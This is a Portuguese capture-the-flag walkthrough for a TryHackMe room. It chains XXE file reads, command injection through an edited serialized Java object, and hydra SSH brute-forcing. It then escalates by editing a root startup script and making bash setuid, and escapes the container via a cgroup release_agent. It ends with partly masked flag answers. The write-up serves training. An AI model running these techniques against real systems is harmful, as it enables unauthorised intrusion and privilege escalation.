# Guia para solução da You're in a cave

[Abrir a sala no TryHackMe](https://tryhackme.com/room/inacave)

Este laboratório combina uma aplicação web, um serviço Java, pistas em arquivos locais e uma fuga de contêiner. Use a AttackBox ou uma máquina Linux conectada à VPN do TryHackMe. Guarde os arquivos que produzir durante a investigação, pois as etapas seguintes reutilizam as pistas anteriores.

## 1. Reconhecimento

Inicie a Lab Machine e substitua `<IP>` pelo endereço apresentado na sala:

```bash
export IP=<IP>
nmap -Pn -sT -p- "$IP"
curl -i "http://$IP/"
curl -i "http://$IP/robots.txt"
```

Observe o site na porta 80, o SSH na porta 2222 e o serviço de ações na porta 3333. Examine as solicitações geradas pela aplicação, especialmente `action.php` e `/matches`. O parâmetro recebido por `action.php` aceita XML e processa entidades externas.

## 2. Ler os arquivos da aplicação por XXE

O script [cave_probe.py](scripts/cave_probe.py) envia uma entidade XML cujo destino é um arquivo local. Teste primeiro um arquivo comum e depois o código-fonte Java da aplicação:

```bash
python3 scripts/cave_probe.py "http://$IP" /etc/passwd
python3 scripts/cave_probe.py "http://$IP" /home/cave/src/RPG.java
```

No código Java, identifique como o serviço restaura um objeto `Action` e repassa valores do objeto a um comando do sistema. `/matches` fornece uma representação serializada de referência. Em vez de executar um serializador Java completo, o script [cave_action.py](scripts/cave_action.py) substitui a string controlada no objeto existente e recalcula seu comprimento. O serviço na porta 3333 recebe a rota manipulada e aciona o comando escolhido.

```bash
python3 scripts/cave_action.py "$IP" 'id'
python3 scripts/cave_action.py "$IP" 'cat /home/cave/info.txt'
```

Use a saída para localizar o texto gravado na porta e o padrão finito da senha do usuário `door`.

## 3. Abrir a porta e usar o GPG

Transforme o padrão obtido em `/home/cave/info.txt` em uma lista de candidatos. O script [cave_words.py](scripts/cave_words.py) mostra como expandir as partes variáveis. Confira o padrão no seu laboratório antes de executá-lo, pois a lista só é válida se corresponder à pista encontrada.

```bash
python3 scripts/cave_words.py > door-passwords.txt
hydra -l door -P door-passwords.txt -s 2222 ssh://$IP
ssh -p 2222 door@"$IP"
```

Antes de trocar de usuário, copie para `/home/door` os dois scripts usados no escape:

```bash
scp -P 2222 scripts/cave_root.py scripts/cave_escape.sh door@"$IP":/home/door/
```

Depois de entrar, enumere `info.txt`, `oldman.gpg` e `skeleton`. O código Java usa o domínio `cave.thm`. O diretório do aventureiro na árvore web sugere o virtual host `adventurer.cave.thm`; adicione-o ao resolvedor local e baixe a chave privada apresentada no site. A senha da chave aparece em `info.txt`, mas uma sequência de controle a esconde na visualização comum. `cat -v` a revela.

```bash
cat -v info.txt
curl -o adventurer.priv "http://adventurer.cave.thm/adventurer.priv"
gpg --import adventurer.priv
gpg --output message --no-tty --decrypt oldman.gpg
cat message
```

O texto descriptografado fornece um item para a próxima etapa. Execute o programa `skeleton` com esse item no inventário e use o resultado para autenticar como `skeleton`:

```bash
export INVENTORY='<ITEM_DO_OLDMAN>'
./skeleton
su skeleton
```

## 4. Elevação dentro do contêiner

Na conta `skeleton`, examine `sudo -l`, `/opt/link/startcon` e o script de inicialização referenciado pelo link. A conta pode usar `sudo /bin/kill`. Mover o link de `/opt/link` para `/tmp` permite alcançar o script de inicialização e editá-lo. Acrescente uma ação temporária que copie `/root/info.txt` para um arquivo legível:

```bash
sudo -l
ls -la /opt/link
mv /opt/link/startcon /tmp/startcon
cat /tmp/startcon
printf '\ncp /root/info.txt /home/skeleton/root-info.txt\nchmod 644 /home/skeleton/root-info.txt\n' >> /tmp/startcon
```

Identifique o processo `su - cave` usado pelo script e encerre-o com o `sudo /bin/kill` permitido. Quando o contêiner reiniciar, leia `/home/skeleton/root-info.txt`.

Para a etapa seguinte, use a mesma execução privilegiada do script para habilitar o bit setuid de `/bin/bash` dentro do contêiner. Ao invocá-lo com `-p`, faça o UID real também virar 0 antes de montar o cgroup. O arquivo [cave_root.py](scripts/cave_root.py) mostra a chamada `os.setuid(0)` usada em nosso teste.

## 5. Sair do contêiner e ler a prova do host

Confira `/etc/mtab`: o contêiner usa um overlay com caminho `upperdir` no host. A montagem de cgroup permite definir `release_agent`, executado pelo host quando um grupo fica vazio. O script [cave_escape.sh](scripts/cave_escape.sh) cria um agente que copia `/root/info.txt` do host para a camada gravável do contêiner. Execute-o apenas depois de obter UID real 0 na etapa anterior.

```bash
python3 /home/door/cave_root.py
```

Leia o arquivo copiado e envie a prova correspondente na pergunta final da sala.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | What was the weird thing carved on the door? | `^ed...` |
| - | 2 | What weapon you used to defeat the skeleton? | `bon...` |
| - | 3 | What is the cave flag? | `THM{no_...}` |
| - | 4 | What is the outside flag? | `THM{dig...}` |

## Arquivos auxiliares

| Arquivo | Para que serve |
| --- | --- |
| [cave_probe.py](scripts/cave_probe.py) | Sonda as respostas do serviço e identifica comandos úteis. |
| [cave_action.py](scripts/cave_action.py) | Envia uma ação ao serviço da caverna para reproduzir a sequência do desafio. |
| [cave_words.py](scripts/cave_words.py) | Organiza a lista de palavras usada na enumeração. |
| [cave_root.py](scripts/cave_root.py) | Executa a verificação final de privilégios no laboratório. |
| [cave_escape.sh](scripts/cave_escape.sh) | Automatiza a etapa de saída do ambiente restrito da sala. |
